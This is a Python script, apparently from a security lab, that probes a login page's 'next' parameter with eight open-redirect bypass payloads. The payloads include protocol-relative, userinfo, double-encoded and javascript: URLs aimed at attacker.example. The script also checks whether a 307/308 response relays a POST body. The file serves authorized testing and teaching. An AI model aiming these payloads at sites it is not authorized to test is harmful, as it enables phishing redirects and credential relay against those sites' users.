#!/usr/bin/env python3
# LAB-ONLY: run this against the redirect lab in v5-lab/open-redirect-chains-lab.yml
# (or any app you own and are authorized to test). It never targets third parties.
#
# What it proves: a redirect validator's failure class is enumerable. Eight probe
# shapes per parameter are enough to distinguish "allowlist works", "allowlist is
# substring-only", "prefix unanchored", and "scheme check absent" -- and to flag
# 307/308 responses as request-relay primitives, not navigation.
#
# Expected output shape:
#   [probe] next=//attacker.example        -> 302 -> //attacker.example   PREFIX-UNANCHORED
#   [probe] next=https://target.com.attacker.example -> 302 ...           SUBSTRING-MATCH
#   [relay ] POST /login 307 -> body forwarded             RELAY-PRIMITIVE
#   [summary] validator class: PREFIX-UNANCHORED (dominant failure)

import http.client
import sys
import urllib.parse

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8000
PATH = "/login"

# Each probe: (label, value, the failure class a 30x to attacker space confirms).
# Order matters -- later probes separate substring vs prefix vs scheme failures.
PROBES = [
    ("baseline-external", "https://attacker.example", "NO-ALLOWLIST"),
    ("protocol-relative", "//attacker.example", "SCHEME-CHECK-ABSENT"),
    ("suffix-host", "https://target.com.attacker.example", "PREFIX-UNANCHORED"),
    ("substring", "https://attacker.example/?q=target.com", "SUBSTRING-MATCH"),
    ("userinfo", "https://target.com@attacker.example", "PARSER-CONFUSION"),
    ("double-encode", "https%253A%252F%252Fattacker.example", "DECODE-ONCE-ONLY"),
    ("tab-octet", "https://attacker.example%09.target.com", "OCTET-NORMALIZATION"),
    ("js-scheme", "javascript:alert(document.domain)", "SCHEME-ALLOWLIST-ABSENT"),
]


def send(method, target, follow=False):
    # We must read Location ourselves: a redirect-following client would hide
    # exactly the header this test classifies. So: raw request, no auto-follow.
    conn = http.client.HTTPConnection(HOST, PORT, timeout=5)
    body = None
    headers = {"Host": "%s:%d" % (HOST, PORT)}
    if method == "POST":
        body = "csrf=lab&user=a&pass=b"
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    conn.request(method, target, body=body, headers=headers)
    resp = conn.getresponse()
    status = resp.status
    location = resp.getheader("Location") or ""
    resp.read()
    conn.close()
    return status, location


def landed(location):
    # The single question that matters: does navigation terminate in attacker
    # space? userinfo tricks keep target.com visible but the host is attacker's.
    if location.startswith("javascript:"):
        return True
    host = urllib.parse.urlsplit(
        location if "//" in location else "//" + location).netloc
    host = host.rsplit("@", 1)[-1].split(":")[0].lower()
    return host in ("attacker.example",) or host.endswith(".attacker.example")


def main():
    hits = {}
    print("[*] probing http://%s:%d%s?next=..." % (HOST, PORT, PATH))
    for label, value, failure in PROBES:
        target = "%s?next=%s" % (PATH, value)
        status, location = send("GET", target)
        hit = 300 <= status < 400 and landed(location)
        print("[probe] %-18s -> %s -> %-42s %s"
              % (label, status, location[:42], failure if hit else ""))
        if hit:
            hits[failure] = hits.get(failure, 0) + 1

    # 307/308 with a body is a different animal: the redirect carries the whole
    # request. One POST through it proves the relay primitive without any
    # allowlist bypass at all.
    status, location = send("POST", PATH)
    if status in (307, 308):
        print("[relay ] POST %s -> %s %s -> RELAY-PRIMITIVE"
              % (PATH, status, location))

    if hits:
        dominant = max(hits, key=hits.get)
        print("[summary] validator failure class: %s (%d probes landed)"
              % (dominant, sum(hits.values())))
    else:
        print("[summary] no probe landed; validator holds against this set")


if __name__ == "__main__":
    main()
